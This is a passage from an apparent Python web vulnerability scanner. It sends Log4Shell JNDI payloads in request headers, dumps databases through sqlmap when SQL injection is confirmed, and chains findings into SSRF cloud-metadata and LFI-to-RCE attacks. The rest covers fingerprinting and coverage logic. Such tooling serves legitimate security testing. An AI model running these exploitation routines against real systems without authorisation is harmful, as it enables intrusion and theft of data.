        ]
        findings = []
        for payload in jndi_payloads:
            headers = [
                f"X-Api-Version: {payload}", f"User-Agent: {payload}",
                f"Referer: {payload}", f"X-Forwarded-For: {payload}",
            ]
            h_args = []
            for h in headers:
                h_args.extend(["-H", h])
            result = await tool._run_command_async(
                ["curl", "-s", "-k", "--max-time", "10"] + h_args + [target],
                timeout=15,
            )
            # Log4j is blind — we can only detect via OOB or response anomalies
            if result.success and result.return_code == 0:
                findings.append(self._make_finding(
                    "log4j", f"Log4Shell Payload Sent — {target}", "info",
                    target, f"JNDI payload injected in headers (check OOB for callback to {canary})", 30
                ))
                break
        return findings

    async def _check_deep_sqli(self, attack: dict, target: str, state: ScanState) -> list[dict]:
        """Deep SQL injection exploitation for confirmed SQLi."""
        tool = self._get_tool("sqlmap")
        context = attack.get("context", {})
        url = context.get("url", target)
        result = await tool._run_command_async(
            ["sqlmap", "-u", url, "--batch", "--dump", "--threads=5",
             "--timeout=20", f"--output-dir={tempfile.gettempdir()}/sqlmap_deep"],
            timeout=300,
        )
        findings = []
        if result.success and ("entries" in result.stdout.lower() or "dumped" in result.stdout.lower()):
            findings.append(self._make_finding(
                "sqli_dump", f"Database Dumped via SQLi — {url}", "critical",
                url, result.stdout[:2000], 95
            ))
        return findings

    async def _check_nuclei_generic(self, attack_type: str, target: str, state: ScanState) -> list[dict]:
        """Fallback: run nuclei templates for specific attack type."""
        tool = self._get_tool("nuclei")
        tag = attack_type.replace("_", "-")
        result = await tool._run_command_async(
            ["nuclei", "-u", target, "-tags", tag, "-silent", "-no-color", "-timeout", "10"],
            timeout=120,
        )
        findings = []
        if result.success and result.stdout.strip():
            for line in result.stdout.strip().split("\n"):
                if line.strip():
                    severity = "medium"
                    for s in ["critical", "high", "medium", "low", "info"]:
                        if f"[{s}]" in line.lower():
                            severity = s
                            break
                    findings.append(self._make_finding(
                        attack_type, f"Nuclei: {line.strip()[:100]}", severity,
                        target, line.strip(), 80
                    ))
        return findings

    def _should_go_deeper(self, state: ScanState) -> bool:
        """Decide if we should expand the attack surface."""
        if state.depth == ScanDepth.LIGHT:
            return False

        # Go deeper if we found critical findings that suggest more attack surface
        critical = [f for f in state.findings if f.get("severity") in ("critical", "high")]
        if len(critical) >= 2 and state.depth == ScanDepth.STANDARD:
            return True

        # Go deeper if coverage is low
        coverage_pct = state.coverage.get("percentage", 0)
        if coverage_pct < 50 and len(state.completed_checks) > 5:
            return True

        return False

    def _expand_attacks(self, state: ScanState) -> list[dict]:
        """Generate additional checks based on findings."""
        new_attacks = []

        for finding in state.findings:
            vuln_type = finding.get("type", "")

            # SQLi found → try deeper extraction
            if vuln_type == "sqli":
                new_attacks.append({
                    "id": f"deep_sqli_{finding.get('param', 'unknown')}",
                    "type": "sqli_deep",
                    "priority": 1,
                    "context": finding,
                })
            # SSRF found → try cloud metadata
            elif vuln_type == "ssrf":
                new_attacks.append({
                    "id": f"ssrf_cloud_{finding.get('param', '')}",
                    "type": "ssrf_cloud_metadata",
                    "priority": 1,
                    "context": finding,
                })
            # LFI found → try RCE via log poisoning
            elif vuln_type == "lfi":
                new_attacks.append({
                    "id": f"lfi_rce_{finding.get('param', '')}",
                    "type": "lfi_to_rce",
                    "priority": 2,
                    "context": finding,
                })

        return new_attacks

    def _is_false_positive(self, finding: dict) -> bool:
        """Check if a finding is a known false positive."""
        fp_id = finding.get("id", "")
        if fp_id in self._fp_patterns:
            return True

        # Heuristic FP detection
        confidence = finding.get("confidence", 100)
        if confidence < 30:
            return True

        return False

    def learn_false_positive(self, finding_id: str):
        """Mark a finding as false positive for future suppression."""
        if finding_id not in self._fp_patterns:
            self._fp_patterns.append(finding_id)
            logger.info(f"[AdaptiveScanner] Learned FP: {finding_id}")

    async def _verify_findings(self, state: ScanState) -> list[dict]:
        """Suppress learned false positives without fabricating verification.

        Reaching this phase is not evidence. A finding keeps its detector-assigned
        state until a category-specific verifier actually confirms it.
        """
        candidates = []
        for finding in state.findings:
            fp_key = f"{finding.get('category', '')}:{finding.get('url', '')}"
            finding_id = finding.get("id", "")
            if (fp_key not in state.false_positives
                    and finding_id not in state.false_positives
                    and finding_id not in self._fp_patterns):
                candidates.append(finding)
        return candidates

    def _calculate_coverage(self, state: ScanState) -> dict:
        """Calculate scan coverage metrics."""
        total = len(state.completed_checks) + len(state.pending_checks)
        completed = len(state.completed_checks)
        return {
            "total_checks": total,
            "completed": completed,
            "percentage": (completed / total * 100) if total > 0 else 0,
            "finding_rate": len(state.findings) / completed if completed > 0 else 0,
        }

    def _get_priority(self, vector: str, depth: ScanDepth) -> int:
        """Assign priority to attack vector based on severity and depth."""
        high_priority = {"sqli", "rce", "deserialization", "log4j", "spring4shell",
                         "jndi_injection", "xp_cmdshell"}
        medium_priority = {"xss", "ssrf", "ssti", "lfi", "xxe", "prototype_pollution",
                           "nosql_injection"}

        if vector in high_priority:
            return 1
        if vector in medium_priority:
            return 2 if depth == ScanDepth.DEEP else 3

        return 4 if depth == ScanDepth.DEEP else 5

    def _parse_whatweb(self, output: str, profile: TechProfile):
        """Parse whatweb output into TechProfile."""
        import re
        tech_map = {
            "Apache": ("web_server", "apache"),
            "Nginx": ("web_server", "nginx"),
            "IIS": ("web_server", "iis"),
            "PHP": ("language", "php"),
            "Python": ("language", "python"),
            "Java": ("language", "java"),
            "ASP.NET": ("language", "dotnet"),
            "Django": ("framework", "django"),
            "Flask": ("framework", "flask"),
            "Laravel": ("framework", "laravel"),
            "Spring": ("framework", "spring"),
            "Rails": ("framework", "rails"),
            "Express": ("framework", "express"),
            "WordPress": ("cms", "wordpress"),
            "Drupal": ("cms", "drupal"),
            "Joomla": ("cms", "joomla"),
            "MySQL": ("database", "mysql"),
            "PostgreSQL": ("database", "postgresql"),
            "jQuery": ("js_frameworks", "jquery"),
            "React": ("js_frameworks", "react"),
            "Angular": ("js_frameworks", "angular"),
            "Vue": ("js_frameworks", "vue"),
        }

        for keyword, (field_name, value) in tech_map.items():
            if keyword.lower() in output.lower():
                if field_name == "js_frameworks":
                    profile.js_frameworks.append(value)
                else:
                    setattr(profile, field_name, value)

    def _parse_headers(self, headers: str, profile: TechProfile):
        """Parse HTTP response headers for technology detection."""
        import re

        header_map = {
            r"Server:\s*(Apache[^\r\n]*)" : ("web_server", "apache"),
            r"Server:\s*(nginx[^\r\n]*)" : ("web_server", "nginx"),
            r"Server:\s*(Microsoft-IIS[^\r\n]*)" : ("web_server", "iis"),
            r"X-Powered-By:\s*(PHP[^\r\n]*)" : ("language", "php"),
            r"X-Powered-By:\s*(Express)" : ("framework", "express"),
            r"X-Powered-By:\s*(ASP\.NET)" : ("language", "dotnet"),
            r"X-Django-" : ("framework", "django"),
            r"cf-ray:" : ("waf", "cloudflare"),
            r"x-sucuri-id:" : ("waf", "sucuri"),
            r"x-akamai-" : ("waf", "akamai"),
            r"server:\s*awselb" : ("waf", "aws_waf"),
        }

        for pattern, (field_name, value) in header_map.items():
            if re.search(pattern, headers, re.IGNORECASE):
                setattr(profile, field_name, value)

    def get_scan_history(self) -> list[dict]:
        """Return scan history."""
        return self._scan_history
